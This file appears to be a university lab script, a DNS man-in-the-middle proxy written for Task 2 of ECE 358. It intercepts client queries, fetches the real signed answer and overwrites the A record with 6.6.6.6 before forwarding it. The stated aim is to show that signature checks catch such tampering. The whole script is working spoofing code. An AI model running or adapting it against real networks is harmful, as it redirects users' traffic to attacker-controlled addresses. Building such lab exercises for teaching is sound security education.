#!/usr/bin/env python3
from __future__ import annotations
"""
ECE 358 Lab - Task 2: DNS Cache Poisoning Proxy (Attacker)

This script runs on h3. It acts as a "Man-in-the-Middle" resolver.
1. Intercepts queries from the Client (h1).
2. Fetches the REAL signed record from the Authoritative Server (h2).
3. POISONS the response by changing the IP address to '6.6.6.6'.
4. Forwards the poisoned packet (with the old signature) to the client.

Goal: Trick the client into caching '6.6.6.6' for 'example.com'.
"""
import socket
import struct

LISTEN_IP = "0.0.0.0"
LISTEN_PORT = 53
REAL_SERVER_IP = "10.0.0.2"  # the authoritative server (h2)
FAKE_IP = "6.6.6.6"          # the malicious IP to inject

def handle_query(sock, query, client_addr):
    try:
        # 1. forward query to the real server
        upstream = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        upstream.settimeout(2.0)
        upstream.sendto(query, (REAL_SERVER_IP, 53))
        
        # 2. receive the valid, signed response
        real_response, _ = upstream.recvfrom(4096)
        upstream.close()
        
        # 3. poison the response (Overwrite IP with FAKE_IP)
        # we keep the original signature to prove that simple IP swapping fails verification.
        poisoned_response = inject_fake_ip(real_response, FAKE_IP)
        
        print(f"[attacker] Poisoning response for {client_addr}: replaced real IP with {FAKE_IP}")
        
        # 4. send poisoned response to client
        sock.sendto(poisoned_response, client_addr)

    except Exception as e:
        print(f"[attacker] Error: {e}")

def inject_fake_ip(packet, new_ip):
    """Parses the DNS packet and overwrites the A-record IP address."""
    try:
        # skip header (12 bytes)
        _, _, qdcount, _, _, _ = struct.unpack("!HHHHHH", packet[:12])
        offset = 12
        
        # skip question section
        for _ in range(qdcount):
            while True:
                length = packet[offset]
                if length == 0: offset += 1; break
                if length >= 0xC0: offset += 2; break
                offset += 1 + length
            offset += 4 # skip Type/Class

        # we are now at the answer section. 
        # structure: Name(2) + Type(2) + Class(2) + TTL(4) + Len(2) -> IP Data
        # total header before IP is 12 bytes.
        ip_start = offset + 12
        
        if ip_start + 4 > len(packet): return packet
            
        new_ip_bytes = bytes([int(x) for x in new_ip.split('.')])
        
        # splice the new IP in, keeping the rest (including the HMAC at the end) intact.
        return packet[:ip_start] + new_ip_bytes + packet[ip_start+4:]

    except Exception:
        return packet

def main():
    print(f"Cache Poisoning Attacker listening on port {LISTEN_PORT}...")
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.bind((LISTEN_IP, LISTEN_PORT))
    while True:
        try:
            data, addr = sock.recvfrom(4096)
            handle_query(sock, data, addr)
        except KeyboardInterrupt: break
        except Exception: pass

if __name__ == "__main__":
    main()